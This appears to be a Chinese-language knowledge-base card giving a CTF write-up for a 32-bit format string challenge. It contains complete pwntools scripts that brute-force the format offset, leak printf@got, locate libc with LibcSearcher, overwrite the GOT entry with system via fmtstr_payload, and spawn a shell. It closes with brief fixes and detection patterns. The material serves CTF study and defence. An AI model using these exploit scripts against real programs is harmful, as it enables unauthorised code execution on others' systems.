---
id: ctf-pwn-32bit-fmtstr-offset-brute-printf-got-system-fmtstr-payload
title: 32 位格式化字符串全流程：for 循环 AAAA,%i$x 爆破参数位置（第 6 个）→ p32(printf_got)+%6$s 泄 libc → LibcSearcher 按 printf 地址定位 libc 版本 → fmtstr_payload(6,{printf_got:system}) 覆写 GOT，再发 /bin/sh 拿 shell
type: scenario
domain: ctf
path: ctf/pwn
technique: i386-fmtstr-offset-brute-leak-libcs-got-system
tags:
- ctf
- pwn
- format-string
- got
- libc
- i386
- pwntools
- fmtstr-payload
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1440
  verified_at: '2026-12-20T21:21:55+08:00'
  notes: 已对照原文核对：AAAA,%i 爆破偏移第 6 位、p32(printf_got)+%6$s 泄 printf、LibcSearcher 输出 libc6-i386_2.23-0ubuntu10、fmtstr_payload(6,{printf_got:system}) 与 /bin/sh 后续均一致；远端地址已去除；卡片无赛事名/题名/flag 值。
url: /docs/ctf/pwn/ctf-pwn-32bit-fmtstr-offset-brute-printf-got-system-fmtstr-payload/
draft: false
kb_aliases:
- 格式化字符串偏移爆破脚本
- AAAA,%i$x 找偏移
- '%6$s 泄 printf 地址'
- LibcSearcher 找 libc
- fmtstr_payload 改 printf_got
- 32 位格式化字符串 GOT 劫持
---

## 一句话结论

32 位格式化字符串题的标准解法：用 `AAAA,%i$x` 循环（i=1..100）爆破出可控参数在第 6 个位置；把 `p32(printf@got)` 放在前 4 字节后用 `%6$s` 把 GOT 里的 printf 真实地址读出来；拿泄漏值在 LibcSearcher 里匹配 libc 版本（libc6-i386_2.23-0ubuntu10），算出 system；最后 `fmtstr_payload(6, {printf_got: system_addr})` 用 `%n` 把 printf@got 改成 system，随后发送 `/bin/sh\x00` 使其当作 printf 参数被 system 执行。

## 原理

- **漏洞**：`printf(用户输入)` 直接把输入当格式串（程序提示 `Do you know repeater?`）。
- **找偏移**：把 `AAAA` 放前 4 字节，格式串 `, %i$x` 依次打印第 i 个参数；当输出出现 `41414141` 时，第 i 个参数就是用户缓冲区的起始——原文脚本跑出 i=6。
- **泄 libc**：`payload = p32(printf@got) + '%6$s'`——第 6 个参数（缓冲区前 4 字节）被当成指针，`%6$s` 把 `printf@got` 处的 libc 地址当字符串输出；取缓冲前 4 字节之后的 4 字节即 `u32(data[4:8])` 得 printf 实际地址。
- **定版本**：把泄漏值扔给 LibcSearcher（`./find printf 0xf75a8020`）得到候选，如 `libc6-i386_2.11.1-0ubuntu7.11` 与 `libc6-i386_2.23-0ubuntu10`；结合题目/本地环境选定后，`system = libc.symbols['system'] - libc.symbols['printf'] + printf_addr`。
- **改 GOT**：`fmtstr_payload(6, {printf_got: system_addr})` 自动生成 `%hn/%hhn` 写链，把 printf@got 覆写为 system；程序下一次 `printf(输入)` 变成 `system(输入)`，发送 `/bin/sh\x00` 即 `system("/bin/sh")`。

## 触发条件

- 存在 `printf(user_input)`（用户输入可控的格式串）且无 `%n` 过滤；
- 32 位、未全 RELRO（GOT 可写）或 Partial RELRO；
- 能泄漏 libc 地址（GOT 已解析）并匹配到对应 libc 版本；
- 覆写目标函数的调用参数可控（这里是 printf 的格式化串参数本身）。

## 利用步骤

1. 跑偏移扫描脚本：`for i in 1..100: 发 'AAAA,%i$x'`，收到含 `41414141` 的响应即拿到偏移（原文 i=6）。
2. 泄漏：`p32(printf_got) + '%6$s'`，从响应第 5..8 字节取 printf 真实地址。
3. LibcSearcher：用泄漏的 printf 地址匹配 libc 版本，计算 system 地址。
4. 覆写：`fmtstr_payload(6, {printf_got: system_addr})` 发送。
5. 发送 `/bin/sh\x00`（此时被 system 接收为命令），进入交互拿 shell。

## PoC

偏移扫描（原文脚本）：

```python
from pwn import *
for i in range(1, 100):
    p = process('./pwn')
    p.recvuntil("Do you know repeater?\n")
    payload = 'AAAA,%' + str(i) + '$x'
    p.sendline(payload)
    try:
        data = p.recv()
        if '41414141' in data:
            print("[+] Found it: {}".format(str(i)))
            break
    except Exception:
        pass
    p.close()
```

完整利用（去掉了远端地址）：

```python
from pwn import *
libc = ELF('./libc6-i386_2.23-0ubuntu10_amd64.so')
elf = ELF('./pwn')

def get_addr(addr):
    p.recvuntil("Do you know repeater?\n")
    payload = p32(addr) + '%6$s'
    p.sendline(payload)
    data = p.recv()
    return u32(data[4:8])

printf_got = elf.got['printf']
printf_addr = get_addr(printf_got)
system_addr = libc.symbols['system'] - libc.symbols['printf'] + printf_addr
payload = fmtstr_payload(6, {printf_got: system_addr})
p.sendline(payload)
p.recvuntil('\n')
p.sendline('/bin/sh\x00')
p.interactive()
```

原文 LibcSearcher 输出：`archive-old-eglibc (id libc6-i386_2.11.1-0ubuntu7.11_amd64)` 与 `ubuntu-xenial-amd64-libc6-i386 (id libc6-i386_2.23-0ubuntu10_amd64)`，最终选用后者。

## 变体与关联

- 关联：[[binary-pwn-format-string-got-hijack]]（`%n` 覆写 GOT 通用原理卡）。
- 关联：[[ctf-pwn-blind-format-string-dump-binary-got-hijack]]（无泄漏时 %n$p 定位栈 + %s dump 的思路）。
- 关联：[[ctf-pwn-amd64-fmtstr-pie-libc-leak-onegadget-exit-got]]（64 位 + PIE 变体）。
- 变体：64 位需先处理参数偏移与地址对齐（fmtstr_payload 自动处理）；PIE 需先泄程序基址；有 canary 时改为改写 `__free_hook`/`__malloc_hook` 等。
- 变体：若覆写 `exit@got` 等参数不可控的函数，需把命令字符串放到对应参数指向的地址；这里覆写 printf 自身最顺。

## 检测与防御

- 本卡为 CTF 格式化字符串题解法。
- 程序侧修复：`printf("%s", buf)`；编译选项 `-Wformat-security`、RELRO=Full、Fortify。
- 检测：输入含 `%1$p`、`%6$s`、`%n`、`AAAA,%i$x` 模式的探测流量；GOT 区在运行期被写。

